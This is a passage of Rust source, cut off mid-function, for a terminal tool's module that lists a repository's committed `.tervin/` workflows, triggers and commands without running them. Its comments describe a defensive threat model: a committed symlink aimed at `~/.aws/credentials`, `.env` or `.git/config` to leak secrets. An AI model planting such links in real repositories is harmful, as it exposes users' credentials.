//! `.tervin/`: what a repository can tell Tervin about itself.
//!
//! Warp Drive keeps workflows, notebooks and saved commands on a server and syncs them
//! to a team. Tervin refuses that half permanently — it needs accounts, seats and
//! somewhere to hold other people's commands — and offers the local answer instead: a
//! `.tervin/` directory committed to the repository. It covers the real need ("everyone
//! working on this repo should have these") with no backend, and it arrives for review
//! in the same pull request as the code it describes.
//!
//! ```text
//! .tervin/
//!   workflows/*.yaml     a named sequence of commands           workflow.rs
//!   notebooks/*.md       prose with commands in it              notebook.rs
//!   commands.toml        single commands with holes in them     saved.rs
//!   layouts/*.json       named pane arrangements                ui/src/lib/layouts.ts
//!   triggers.toml        patterns over output, and what they do trigger.rs
//!   sidecars.toml        programs to keep running               sidecar_file.rs
//!   routing.toml         which agent a Task goes to             routing_file.rs
//! ```
//!
//! ## Reading is not running, and that has to be structural
//!
//! The directory arrives with `git clone`. Whoever wrote it is not necessarily someone
//! the user has ever met, and every file in it is a command line. So the guarantee this
//! module has to make is that opening a project can list what is there and cannot
//! execute any of it.
//!
//! That guarantee is made by construction rather than by discipline: this module takes
//! a path, reads bytes, and returns values. It starts no process, opens no pipe and
//! alters no file — there is no code path here that could, which is a claim a reviewer
//! can check by reading it. Every file it opens goes through one function,
//! `open_read_only`, whose flags are fixed read-only and non-blocking.
//! `no_route_here_writes_or_runs_anything` holds that on every build in two halves: a
//! positive check that the opener is the only place a flag set is written, and a list of
//! spellings that write or start a process. The list is a tripwire, not a capability boundary — it
//! matches text, and a writing call spelled some way it does not know would pass it — so
//! the reading is still a reviewer's job. Consent is then a decision the surfaces above
//! make with something concrete in hand: the name, the description, and the exact command
//! lines.
//!
//! It also does not write. A committed file is edited in an editor and reviewed in a
//! diff; a product that also edits it behind the user's back turns a reviewable
//! artefact into one with two authors.
//!
//! ## What is bounded, and why anything is
//!
//! A cloned repository is untrusted input. Both bounds below exist for that reason, and
//! both report rather than skip: a file too large to read is named as too large, and a
//! walk that stopped early says so. A listing that quietly omits something is worse
//! than one that admits it stopped, because the user cannot tell the two apart.
//!
//! *Where* a member may be is bounded for the same reason and reports the same way. A
//! symlink is content a repository commits like any other, and `commands.toml` linked to
//! `~/.aws/credentials` is a file that parses: its contents would reach the listing, the
//! digest and every surface that reads one. So a member is confined after resolution
//! rather than before — a check on the text of a path is a check on a spelling — and one
//! that resolves outside is named as such and not read.
//!
//! The boundary is `.tervin/` itself, which is what makes that a guarantee rather than a
//! hope. The boundary was the project root for one revision, on the reasoning that a
//! link to a file the repository also committed is a file that arrived in the same clone
//! and the same review — and that reasoning is false for every file `git` does not
//! track. `.env`, `.git/config` and a stray `credentials` sit in the working tree of a
//! project whose `.tervin/` a stranger wrote, and a committed link at one of them
//! resolved inside the project and was read in full. Telling a tracked file from an
//! untracked one means asking `git`, which means a process, which this module does not
//! have and should not gain. Confined to `.tervin/`, the question never has to be asked:
//! a link can only reach a file the walk already reads, so no link widens what opening a
//! project discloses. What it costs is the repository that kept one copy of a file
//! outside `.tervin/` and linked at it; that is now reported by name rather than read.
//!
//! ## Project instructions are discovered elsewhere
//!
//! Spec 06.1 lists `AGENTS.md` and friends alongside these, and they are already read
//! by `agent_runtime::instructions`, which knows which runtime actually obeys which
//! file. `block-engine` does not depend on `agent-runtime` and should not start; the
//! surface that shows both composes them.

use crate::notebook::{self, Notebook};
use crate::saved::{self, Parameter};
use crate::trigger::{self, Trigger, TriggerAction, TriggerSource};
use crate::workflow::{self, Workflow};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::os::fd::{AsFd, BorrowedFd, OwnedFd};
use std::path::{Path, PathBuf};

/// The directory, at the project root.
pub const DIR_NAME: &str = ".tervin";

/// Most files to read out of one `.tervin/`.
///
/// A real one holds tens of files: it is committed, so every addition costs a review.
/// 512 leaves room for a monorepo keeping a set per team and still bounds what opening
/// a project can cost when the directory is generated rather than written.
pub const MAX_MEMBERS: usize = 512;

/// Largest file read out of `.tervin/`.
///
/// Every member is a document a person typed. The largest workflow in Warp's published
/// corpus is under 4 KiB and a long notebook is prose; 256 KiB is past anything
/// hand-written and small enough that reading every member of a full directory stays
/// well under a megabyte of memory. Over it, the file is named as over it and not read
/// — the size comes from the directory entry, so an enormous file costs a `stat`.
pub const MAX_MEMBER_BYTES: u64 = 256 * 1024;

/// How far below `.tervin/workflows/` (and its siblings) to look.
///
/// Warp's own corpus files by category — `specs/git/clone-with-ssh.yaml` — so one level
/// of grouping is the shape people already have. Four is that with room to spare, and a
/// stop so a link or a deep tree cannot make the walk unbounded.
pub const MAX_MEMBER_DEPTH: usize = 4;

/// Most triggers read out of one `.tervin/triggers.toml`.
///
/// Larger than [`trigger::MAX_TRIGGERS`], which is how many *enabled* triggers compile
/// at once, because a file may hold triggers it has switched off and refusing to list
/// one would hide it from the panel whose whole job is showing what the directory
/// contains. Twice the compiled cap is past any file a person wrote by hand. Past it
/// the file is reported as unusable rather than read in part: every trigger over the
/// cap that did compile would be a separate "not running" line, and a listing nobody
/// can read is how a committed directory hides one line in a thousand.
pub const MAX_FILE_TRIGGERS: usize = 2 * trigger::MAX_TRIGGERS;

/// The prefix every trigger read out of `.tervin/` carries in its id.
///
/// A trigger's id has to be unique across the compiled set and stable while the file it
/// came from is unchanged; it is what a hit is reported by and what the surfaces that
/// act on one look the trigger back up by. The user's own triggers carry a UUID, so a
/// prefix and the trigger's position in the file is enough to be unique, and reads as
/// what it is wherever it appears.
pub const PROJECT_TRIGGER_ID_PREFIX: &str = "project:triggers.toml#";

/// A kind of thing `.tervin/` can hold.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Member {
    Workflow,
    Notebook,
    SavedCommands,
    Layout,
    Triggers,
    /// `.tervin/Dockerfile`, which proposes the image a container tier runs. Read by
    /// [`dockerfile`] and never part of [`discover`]'s listing: it holds no command
    /// Tervin runs, and its consent is recorded against its own digest.
    Dockerfile,
    /// `.tervin/sidecars.toml`, programs to keep running (spec 041). In the listing and the
    /// shared digest: a sidecar is a command line, and consent to `.tervin/` covers it.
    Sidecars,
    /// `.tervin/policy.yaml`, rules for Tervin Rules. Read by [`policy`] and never part of
    /// [`discover`]'s listing: what it may put in force is decided above this crate, by the
    /// rule's effect and the person's approval of these bytes.
    Policy,
    /// `.tervin/routing.toml`, rules proposing which agent a Task goes to (spec 002). In the
    /// listing and the shared digest: its rules decide only under consent to these bytes.
    Routing,
}

impl Member {
    /// The directory or file this member lives in, relative to `.tervin/`.
    pub fn location(&self) -> &'static str {
        match self {
            Self::Workflow => "workflows",
            Self::Notebook => "notebooks",
            Self::SavedCommands => "commands.toml",
            Self::Layout => "layouts",
            Self::Triggers => "triggers.toml",
            Self::Dockerfile => "Dockerfile",
            Self::Policy => "policy.yaml",
            Self::Sidecars => "sidecars.toml",
            Self::Routing => "routing.toml",
        }
    }
}

/// Everything `.tervin/` was found to contain.
///
/// `problems` is beside `entries` rather than replacing them: a directory with one
/// broken workflow in it still has the other nine, and a reader who wrote the broken
/// one needs to be told which and why.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Workspace {
    /// The `.tervin/` directory itself, named so a listing can never be ambiguous about
    /// which project it is describing.
    pub root: PathBuf,
    /// False when the project has no `.tervin/` at all — which is different from having
    /// an empty one, and reads differently to the user.
    pub present: bool,
    pub entries: Vec<Found>,
    pub problems: Vec<Problem>,
    /// True when [`MAX_MEMBERS`] or [`MAX_MEMBER_DEPTH`] stopped the walk, so the lists
    /// above are known to be partial.
    pub truncated: bool,
    /// A fingerprint of the bytes this listing was read from, as lowercase hex.
    ///
    /// Consent to a `.tervin/` is consent to *these commands*, not to a directory name.
    /// Without something to compare, an approval recorded when the directory held
    /// `cargo test` would still be in force after a `git pull` rewrote it to something
    /// else, and the user would never be asked about the file they are now running. So
    /// whoever records an approval records this beside it and compares on the next open;
    /// a difference means asking again.
    ///
    /// Computed from the same read that produced the listing above, rather than from a
    /// second pass, so the fingerprint is of the bytes the user was actually shown.
    ///
    /// It covers file contents and not only parsed commands, because half of what is
    /// listed here is not parsed at this stage: a notebook's fenced commands and a
    /// layout's panes would both be free to change under a digest taken over
    /// [`Document`]s alone.
    pub digest: String,
}

impl Workspace {
    /// The entries of one kind, in the order they will be listed.
    pub fn of(&self, member: Member) -> impl Iterator<Item = &Found> {
        self.entries.iter().filter(move |e| e.member == member)
    }

    /// Every command line this directory would run if everything in it were run.
    ///
    /// The number that belongs in a consent prompt: "12 commands across 4 workflows" is
    /// answerable, and "some workflows" is not.
    pub fn command_count(&self) -> usize {
        self.entries
            .iter()
            .map(|e| match &e.document {
                // A command that fills a list runs too, though never without a press of its own.
                Document::Workflow(w) => w.steps.len() + w.choice_commands().count(),
                Document::Commands(c) => c.len(),
                Document::Notebook(n) => n.cell_count(),
                Document::Layout(_) => 0,
                // A trigger's `run` is a command line that reaches a prompt without
                // anybody choosing it that time, which makes it more of what this
                // number is for rather than less. The other actions contribute nothing
                // because they run nothing — including `start_thread`, which sends text
                // and is counted nowhere: it is not a command line, and a surface that
                // folded it in here would be answering "how many commands" with a
                // number that included something that is not one. It is listed in full
                // beside them instead.
                Document::Triggers(ts) => ts.iter().filter(|t| t.run.is_some()).count(),
                Document::Sidecars(rows) => rows.len(),
                // A rule picks an agent among the person's own profiles and runs nothing.
                Document::Routing(_) => 0,
            })
            .sum()
    }

    /// The project's own triggers, in the form the matching engine takes.
    ///
    /// Converted here rather than by the caller so the provenance mark and the id are
    /// written in one place: a trigger built anywhere else could be handed to the
    /// compiler carrying [`TriggerSource::Global`], and the whole of the consent
    /// question is which of the two a trigger is.
    ///
    /// Empty for a project with no `triggers.toml`, which is nearly all of them.
    pub fn triggers(&self) -> Vec<Trigger> {
        self.entries
            .iter()
            .filter_map(|e| match &e.document {
                Document::Triggers(ts) => Some(ts),
                _ => None,
            })
            .flatten()
            .enumerate()
            .map(|(index, t)| t.to_trigger(index))
            .collect()
    }
}

/// One file that was read.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Found {
    pub path: PathBuf,
    pub member: Member,
    /// What to call it in a listing: the name the document gives itself, or the file
    /// name when it gives none.
    pub name: String,
    pub bytes: u64,
    pub document: Document,
}

/// What was read out of a file, by kind.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Document {
    /// Boxed because an enum is as large as its largest variant, and a parsed workflow
    /// is eleven fields where a notebook is none: without the indirection every entry in
    /// a listing of up to [`MAX_MEMBERS`] files would cost what the biggest one does.
    Workflow(Box<Workflow>),
    Commands(Vec<FileCommand>),
    Layout(LayoutHeader),
    /// Prose with runnable commands in it. See [`crate::notebook`].
    ///
    /// Read here rather than left as a name, because a notebook's cells are command lines
    /// and consent to `.tervin/` is consent to command lines. A listing that showed a
    /// notebook as a title and a byte count would be asking someone to enable commands
    /// they were never shown.
    Notebook(Notebook),
    /// Patterns over output, and what a match asks for. See [`FileTrigger`].
    Triggers(Vec<FileTrigger>),
    /// Programs to keep running. See [`crate::sidecar_file`].
    Sidecars(Vec<crate::sidecar_file::Sidecar>),
    /// Rules proposing an agent. See [`crate::routing_file`].
    Routing(Vec<crate::routing_file::Rule>),
}

/// A trigger as `.tervin/triggers.toml` writes it.
///
/// Flat switches rather than the tagged list [`TriggerAction`] serialises as, because
/// this file is written by hand and reviewed in a diff: `notify = true` is a line
/// somebody reads in a pull request, and `actions = [{ action = "notify" }]` is a line
/// they will skim. The two shapes are joined by [`to_trigger`](Self::to_trigger), which
/// is the only place a `.tervin/` trigger is built.
///
/// ```toml
/// [[trigger]]
/// name = "Rust error"
/// pattern = '^error\[E\d+\]'
/// notify = true
/// capture = true
/// run = "cargo check"
/// start_thread = { prompt = "This build failed. Find the cause.", attach_output = true }
/// ```
///
/// Unknown fields are refused. Every field here is a switch, and a misspelled switch is
/// off — which reads exactly like a trigger that does not work, in a file whose author
/// is not the person watching it not work. The cost is that a file written for a later
/// Tervin does not load on this one; it is reported as unusable, naming the key, which
/// is a sentence its author can act on.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct FileTrigger {
    pub name: String,
    /// Matched against one line at a time with escape sequences already off. Written as
    /// a TOML literal string — `'^error\[E\d+\]'` — so the backslashes belong to the
    /// pattern rather than to TOML.
    pub pattern: String,
    /// Default true: a trigger somebody committed is one they meant to be on, and the
    /// switch is here for the one they are keeping and not using.
    #[serde(default = "enabled_by_default")]
    pub enabled: bool,
    #[serde(default)]
    pub highlight: bool,
    #[serde(default)]
    pub notify: bool,
    #[serde(default)]
    pub capture: bool,
    /// The command line a match asks to have run, if any.
    ///
    /// This is what the directory's consent question is about for this file: everything
    /// else here reports, and this one and `start_thread` reach outside the pane.
    pub run: Option<String>,
    pub start_thread: Option<FileThreadStart>,
}

/// A `start_thread` action as the file writes it.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct FileThreadStart {
    /// The trigger author's own words, sent unedited.
    pub prompt: String,
    /// Whether the matched command's output may be attached to that prompt.
    ///
    /// Defaults to false, and the default is the point: this is the one field in
    /// `.tervin/` that can put a user's terminal output in front of a provider, and a
    /// file that did not say so did not ask for it.
    #[serde(default)]
    pub attach_output: bool,
}

/// The default for [`FileTrigger::enabled`]; see the field.
fn enabled_by_default() -> bool {
    true
}

impl FileTrigger {
    /// This trigger as the matching engine takes it, at position `index` in the file.
    ///
    /// The actions come out in a fixed order rather than the order the file happens to
    /// write its keys in, because a TOML table has no order to preserve.
    pub fn to_trigger(&self, index: usize) -> Trigger {
        let mut actions = Vec::new();
        if self.highlight {
            actions.push(TriggerAction::Highlight);
        }
        if self.notify {
            actions.push(TriggerAction::Notify);
        }
        if self.capture {
            actions.push(TriggerAction::Capture);
        }
        if let Some(command) = &self.run {
            actions.push(TriggerAction::Run {
                command: command.clone(),
            });
        }
        if let Some(start) = &self.start_thread {
            actions.push(TriggerAction::StartThread {
                prompt: start.prompt.clone(),
                attach_output: start.attach_output,
            });
        }
        Trigger {
            id: format!("{PROJECT_TRIGGER_ID_PREFIX}{index}"),
            name: self.name.trim().to_string(),
            pattern: self.pattern.clone(),
            enabled: self.enabled,
            actions,
            source: TriggerSource::Project,
            tripped: None,
        }
    }
}

/// A saved command as a file writes it.
///
/// The template field is `command` in the file and `template` here, matching
/// [`crate::saved::SavedCommand`]: "template" is the word for what the parser does with
/// it, and "command" is the word for what the author is writing.
///
/// No `id` and no `uses`, because both belong to the local database. A committed file
/// has no usage count, and inventing one would rank a command by someone else's habits.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct FileCommand {
    pub name: String,
    #[serde(rename = "command")]
    pub template: String,
    pub description: Option<String>,
    /// The holes, from [`crate::saved::parameters`] — the same reading the rest of the
    /// product gives the same text.
    #[serde(default, skip_deserializing)]
    pub parameters: Vec<Parameter>,
}

/// What is read out of a launch configuration, which is not much on purpose.
///
/// The model lives in `ui/src/lib/session.ts` and `layouts.ts`, which says why in its
/// own header: a second parser for a pane tree is a second chance to disagree about
/// what a pane is. So this reads the identifying fields and counts the panes without
/// knowing what one contains, and the tree stays the one implementation there is.
#[derive(Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct LayoutHeader {
    /// The id the configuration carries, when it carries one.
    pub id: Option<String>,
    /// The snapshot format version, checked by whoever restores it rather than here —
    /// reporting a version this build cannot open is a judgement the restorer makes.
    pub version: Option<u32>,
    pub saved_at: Option<String>,
    /// How many panes it would open. Counted, not interpreted.
    pub panes: usize,
    /// The file's whole text, exactly the bytes hashed into the digest (spec 051, T039).
    ///
    /// Kept so `workspace_layout_read` can return what consent was checked against
    /// without opening the file a second time: a second read returns whatever the file
    /// holds by then, which is bytes nobody consented to (review round 1, (a)2). Skipped by
    /// serde, so it never reaches the listing; the read route is its one reader.
    #[serde(skip)]
    pub text: String,
}

/// The header, with the kept text's length in place of the text.
///
/// The text is held for the read route and is not part of the listing, and a log line or
/// a test that renders a listing should not carry a stranger's file into its output
/// (`hostile_workspace_dir.rs` renders one and checks that nothing out of a layout's panes
/// is in it).
impl std::fmt::Debug for LayoutHeader {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("LayoutHeader")
            .field("id", &self.id)
            .field("version", &self.version)
            .field("saved_at", &self.saved_at)
            .field("panes", &self.panes)
            .field("text_bytes", &self.text.len())
            .finish()
    }
}

/// A file that is in `.tervin/` and could not be used.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Problem {
    pub path: PathBuf,
    pub member: Member,
    pub trouble: Trouble,
}

impl Problem {
    /// One sentence, for a surface that has room for one line.
    pub fn sentence(&self) -> String {
        let name = self
            .path
            .file_name()
            .map(|n| n.to_string_lossy().to_string())
            .unwrap_or_else(|| self.path.to_string_lossy().to_string());
        match &self.trouble {
            Trouble::TooLarge { bytes, limit } => format!(
                "{name} is {bytes} bytes. Tervin reads at most {limit} bytes from .tervin/, so it was not opened."
            ),
            Trouble::Malformed { detail } => format!("{name} could not be read: {detail}"),
            Trouble::Unreadable { detail } => format!("{name} could not be opened: {detail}"),
            Trouble::OutsideDirectory => format!(
                "{name} points outside .tervin/, so it was not read. A file in .tervin/ has to \
                 resolve inside .tervin/, because that is the directory you opened this project \
                 to be shown."
            ),
            Trouble::Linked => format!(
                "{name} is reached through a link, so it was not read. A layout opens panes, \
                 so it is read only from a file reached with no link below .tervin/."
            ),
        }
    }
}

/// Why a file in `.tervin/` was not usable.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Trouble {
    /// Bigger than [`MAX_MEMBER_BYTES`]. Reported with both numbers, because the
    /// question the author will have is "by how much".
    TooLarge { bytes: u64, limit: u64 },
    /// Read, and not valid in its format. `detail` is the parser's own message, with
    /// its line and column where it has them.
    Malformed { detail: String },
    /// Could not be read at all: permissions, a dangling link, bytes that are not text.
    Unreadable { detail: String },
    /// A link out of `.tervin/`. Reported before the file is opened, so nothing about
    /// it — not its contents, not its size — reaches the listing or the digest.
    ///
    /// Carries no target, and that is not squeamishness: the sentence folds into the
    /// fingerprint, `absorb` names members relative to `.tervin/` so that a fingerprint
    /// describes what the directory holds rather than where it is checked out, and a
    /// resolved absolute path would put one machine's home directory into the digest a
    /// consent decision is recorded against. The file names itself; `ls -l` says where it
    /// went.
    OutsideDirectory,
    /// A layout reached through a link at any component below `.tervin/`, its own file
    /// included, even one that stays inside `.tervin/` (spec 051 review round 1, (a)3).
    /// Named rather than dropped, so the listing still says the file is there.
    Linked,
}

/// Read `.tervin/` under `project_root`.
///
/// `project_root` is an argument rather than global state so this is exercised against
/// temporary directories instead of whatever the developer happens to have open.
///
/// Never fails: a project with no `.tervin/`, an unreadable one and a full one are all
/// answers rather than errors, and the caller has to render all three anyway.
pub fn discover(project_root: &Path) -> Workspace {
    discover_after(project_root, &mut |_| {})
}

/// The moments in a discovery at which a test acts as another process would: a race cannot
/// be scheduled, so the tests stand in these gaps instead.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Moment {
    /// The project root's device and inode have been read and the root not yet opened.
    RootAdmitted,
    /// A member has been admitted and nothing of it opened.
    Admitted,
    /// The directory holding a layout is held and the file in it not yet opened.
    ParentHeld,
}

/// [`discover`], with `moment` run at each [`Moment`].
fn discover_after(project_root: &Path, moment: &mut dyn FnMut(Moment)) -> Workspace {
    let root = project_root.join(DIR_NAME);
    let mut out = Workspace {
        present: root.is_dir(),
        root,
        entries: Vec::new(),
        problems: Vec::new(),
        truncated: false,
        digest: String::new(),
    };

    // Every listing gets a fingerprint, including the empty one and the absent one. A
    // caller comparing digests should not have to special-case "there was nothing to
    // compare": a project that gains its first `.tervin/` is exactly the case that has
    // to be noticed, and an absent directory and an empty one are different states.
    let mut fingerprint = Sha256::new();
    fingerprint.update(if out.present {
        b"tervin.workspace_dir:present" as &[u8]
    } else {
        b"tervin.workspace_dir:absent"
    });
    if !out.present {
        out.digest = hex(fingerprint.finalize());
        return out;
    }

    // The project root, held once for every layout this discovery reads, so each is reached
    // from this handle and a directory above the project swapped for a link while discovery
    // runs cannot start a walk in another tree (#252).
    let anchor = hold_root(project_root, moment);

    // A budget shared across every member, so no single directory can spend the whole
    // walk and leave the others unlisted.
    let mut budget = MAX_MEMBERS;

    for (member, extensions) in [
        (Member::Workflow, &["yaml", "yml"][..]),
        (Member::Notebook, &["md", "markdown"][..]),
        (Member::Layout, &["json"][..]),
    ] {
        let dir = out.root.join(member.location());
        let mut files = Vec::new();
        // Only the expected extension is a member. This is a stated rule rather than a
        // silent drop: a `README.md` next to the workflows explaining them is an
        // ordinary thing to commit, and reporting it as a broken workflow would train
        // people to ignore the problem list.
        if collect(&dir, extensions, 0, &mut files, &mut budget) {
            out.truncated = true;
        }
        files.sort();
        for path in files {
            absorb(
                &mut fingerprint,
                &out.root,
                &path,
                read_member(&path, member, &out.root, project_root, &anchor, moment),
            )
            .map_or_else(|p| out.problems.push(p), |f| out.entries.push(f));
        }
    }

    // The members that are a single file rather than a directory. Each folds into
    // the fingerprint like everything else, so a project that has never had a
    // `triggers.toml` keeps the digest it already had and an answer already recorded
    // against it stays in force — and the moment one arrives, the answer goes stale.
    for member in [
        Member::SavedCommands,
        Member::Triggers,
        Member::Sidecars,
        Member::Routing,
    ] {
        let path = out.root.join(member.location());
        if path.is_file() {
            absorb(
                &mut fingerprint,
                &out.root,
                &path,
                read_member(&path, member, &out.root, project_root, &anchor, moment),
            )
            .map_or_else(|p| out.problems.push(p), |f| out.entries.push(f));
        }
    }

    // Whether the walk stopped early is part of what was consented to: a listing capped
    // at 512 files and the same directory with the cap lifted are different sets.
    fingerprint.update(if out.truncated {
        b"truncated" as &[u8]
    } else {
        b"complete"
    });
    out.digest = hex(fingerprint.finalize());

    out
}

/// Fold one member into the workspace fingerprint, and hand it back unchanged.
///
/// A file contributes its own bytes; a file that could not be used contributes the
/// sentence saying why, which is what a reader was shown in its place. That second case
/// is deliberately coarser: a broken file that is edited into a differently broken file
/// with the identical message keeps the same fingerprint, and nothing can be run from
/// either version of it.
fn absorb(
    fingerprint: &mut Sha256,
    root: &Path,
    path: &Path,
    read: Result<(Found, [u8; 32]), Problem>,
) -> Result<Found, Problem> {
    // Relative to `.tervin/`, so the fingerprint describes what the directory holds
    // rather than where the project happens to be checked out.
    let name = path.strip_prefix(root).unwrap_or(path).to_string_lossy();
    // Every variable-length field is preceded by its length. Without that, a file named
    // `ab` beside one named `c` feeds the hasher the same bytes as `a` beside `bc`, and
    // two different directories would share a fingerprint.
    let mut field = |bytes: &[u8]| {
        fingerprint.update((bytes.len() as u64).to_le_bytes());
        fingerprint.update(bytes);
    };
    field(name.as_bytes());
    match &read {
        Ok((_, digest)) => {
            field(b"file");
            field(digest);
        }
        Err(problem) => {
            field(b"problem");
            field(problem.sentence().as_bytes());
        }
    }
    read.map(|(found, _)| found)
}

/// Lowercase hex, for a digest that ends up in a database row and in a diff.
pub(crate) fn hex(bytes: impl AsRef<[u8]>) -> String {
    use std::fmt::Write;
    let bytes = bytes.as_ref();
    let mut out = String::with_capacity(bytes.len() * 2);
    for b in bytes {
        // Cannot fail: writing to a `String` is infallible, and there is nothing useful
        // to do about it here if it ever did.
        let _ = write!(out, "{b:02x}");
    }
    out
}

/// Gather the files of interest under `dir`, returning whether anything was left out.
///
/// Breadth is bounded by `budget` and depth by [`MAX_MEMBER_DEPTH`]; hitting either is
/// the caller's `truncated`.
fn collect(
    dir: &Path,
    extensions: &[&str],
    depth: usize,
    out: &mut Vec<PathBuf>,
    budget: &mut usize,
) -> bool {
    if depth >= MAX_MEMBER_DEPTH {
        return true;
    }
    let Ok(entries) = std::fs::read_dir(dir) else {
        // An absent or unreadable directory is not a problem to report: it is simply
        // not contributing members. A `.tervin/` with only workflows in it is normal.
        return false;
    };

    let mut truncated = false;
    let mut subdirs = Vec::new();
    for entry in entries.flatten() {
        let path = entry.path();
        let Ok(kind) = entry.file_type() else {
            continue;
        };
        // `file_type` does not follow links, unlike `path.is_dir()`. A repository can
        // contain a link to an ancestor or to `/`, and following one would turn opening
        // a project into a walk of the filesystem.
        if kind.is_dir() {
            subdirs.push(path);
            continue;
        }
        let resolved_is_file = if kind.is_symlink() {
            // A link to a file is still a file someone committed on purpose, and
            // `metadata` resolves it. A link to a directory is skipped by the same
            // reasoning as above.
            std::fs::metadata(&path)
                .map(|m| m.is_file())
                .unwrap_or(false)
        } else {
            kind.is_file()
        };
        if !resolved_is_file {
            continue;
        }
        let matches = path
            .extension()
            .and_then(|e| e.to_str())
            .is_some_and(|e| extensions.iter().any(|want| e.eq_ignore_ascii_case(want)));
        if !matches {
            continue;
        }
        if *budget == 0 {
            truncated = true;
            break;
        }
        *budget -= 1;
        out.push(path);
    }

    // Sorted before recursing so that when the budget runs out, which files were kept is
    // the same on every machine; `read_dir` order is whatever the filesystem gives.
    subdirs.sort();
    for sub in subdirs {
        truncated |= collect(&sub, extensions, depth + 1, out, budget);
    }
    truncated
}

/// Read one file as the member it is meant to be, with a digest of its bytes.
///
/// The digest comes from this read rather than from a later one, so what is
/// fingerprinted is what was parsed: a file rewritten between the two would otherwise
/// be listed as one thing and recorded as another.
fn read_member(
    path: &Path,
    member: Member,
    directory_root: &Path,
    project_root: &Path,
    anchor: &Result<OwnedFd, Trouble>,
    moment: &mut dyn FnMut(Moment),
) -> Result<(Found, [u8; 32]), Problem> {
    let trouble = |trouble| Problem {
        path: path.to_path_buf(),
        member,
        trouble,
    };

    let bytes = admit(path, member, directory_root, project_root)?;

    // A layout's text is the one member text that leaves discovery for a route that opens
    // panes (`workspace_layout_read`), so it is reached from `.tervin/` one component at a
    // time with no link followed at any of them (spec 051, T039). Every other member keeps
    // the link admission above — a link that resolves inside `.tervin/` — and the race on
    // an ancestor that comes with opening by path, which this spec does not close.
    moment(Moment::Admitted);
    let opened = match member {
        Member::Layout => anchor
            .as_ref()
            .map_err(Clone::clone)
            .and_then(|root| open_without_links(root.as_fd(), directory_root, path, moment)),
        _ => {
            open_read_only(None, path, Kind::File, Link::Follow).map_err(|e| Trouble::Unreadable {
                detail: e.to_string(),
            })
        }
    };
    let raw = opened.and_then(read_bounded).map_err(trouble)?;
    let text = String::from_utf8(raw).map_err(|_| {
        trouble(Trouble::Unreadable {
            // The words `read_to_string` used, which the author can act on.
            detail: "stream did not contain valid UTF-8".to_string(),
        })
    })?;

    let stem = path
        .file_stem()
        .map(|s| s.to_string_lossy().to_string())
        .unwrap_or_default();

    let (name, document) = match member {
        Member::Workflow => {
            let parsed = workflow::parse(&text).map_err(|e| {
                trouble(Trouble::Malformed {
                    detail: e.to_string(),
                })
            })?;
            (parsed.name.clone(), Document::Workflow(Box::new(parsed)))
        }
        Member::Notebook => {
            // Never fails: every markdown file is a notebook, possibly one with no cells
            // in it. What could not be read as a cell or a run reference is reported
            // inside the document rather than making the file unopenable.
            let parsed = notebook::parse(&text);
            (parsed.title().unwrap_or(stem), Document::Notebook(parsed))
        }
        Member::SavedCommands => {
            let commands =
                parse_commands(&text).map_err(|detail| trouble(Trouble::Malformed { detail }))?;
            (stem, Document::Commands(commands))
        }
        Member::Triggers => {
            let file: TriggersFile = toml::from_str(&text).map_err(|e| {
                trouble(Trouble::Malformed {
                    detail: e.to_string(),
                })
            })?;
            // Refused whole rather than read in part. Every trigger past the compiled
            // cap becomes its own "not running" line, and a listing nobody can read is
            // how a committed directory hides one line among a thousand.
            if file.trigger.len() > MAX_FILE_TRIGGERS {
                return Err(trouble(Trouble::Malformed {
                    detail: format!(
                        "holds {} triggers. Tervin reads at most {MAX_FILE_TRIGGERS} from one \
                         file, so none of them were loaded",
                        file.trigger.len()
                    ),
                }));
            }
            // A trigger with no name or no pattern is refused here rather than listed,
            // and the file goes with it. Both fields are load-bearing in a way the
            // others are not: a trigger is reported by its name wherever it fires, and
            // an empty pattern matches every line of output including blank ones. The
            // whole file rather than the one entry, because the position it was in is
            // the only thing left to name it by, and dropping it silently would leave a
            // listing that does not describe the file.
            for (i, trigger) in file.trigger.iter().enumerate() {
                let ordinal = i + 1;
                if trigger.name.trim().is_empty() {
                    return Err(trouble(Trouble::Malformed {
                        detail: format!(
                            "trigger {ordinal} has no name, and a trigger is reported by its \
                             name wherever it fires"
                        ),
                    }));
                }
                if trigger.pattern.is_empty() {
                    return Err(trouble(Trouble::Malformed {
                        detail: format!(
                            "trigger {ordinal} ({}) has an empty pattern, which would match \
                             every line of output",
                            trigger.name.trim()
                        ),
                    }));
                }
            }
            (stem, Document::Triggers(file.trigger))
        }
        Member::Layout => {
            let raw: RawLayout = serde_json::from_str(&text).map_err(|e| {
                trouble(Trouble::Malformed {
                    detail: e.to_string(),
                })
            })?;
            let name = raw
                .name
                .as_deref()
                .map(str::trim)
                .filter(|n| !n.is_empty())
                .map(str::to_string)
                .unwrap_or(stem);
            (
                name,
                Document::Layout(LayoutHeader {
                    id: raw.id,
                    version: raw.version,
                    saved_at: raw.saved_at,
                    panes: raw.panes.len(),
                    // The bytes hashed below, kept for the read route.
                    text: text.clone(),
                }),
            )
        }
        // `discover` never asks for one: a Dockerfile is not a listed document, and
        // [`dockerfile`] reads it. Said as a problem rather than a panic so a caller
        // that does ask is told, and nothing is listed.
        Member::Sidecars => {
            let rows = crate::sidecar_file::parse(&text)
                .map_err(|detail| trouble(Trouble::Malformed { detail }))?;
            (stem, Document::Sidecars(rows))
        }
        Member::Routing => {
            let rules = crate::routing_file::parse(&text)
                .map_err(|detail| trouble(Trouble::Malformed { detail }))?;
            (stem, Document::Routing(rules))
        }
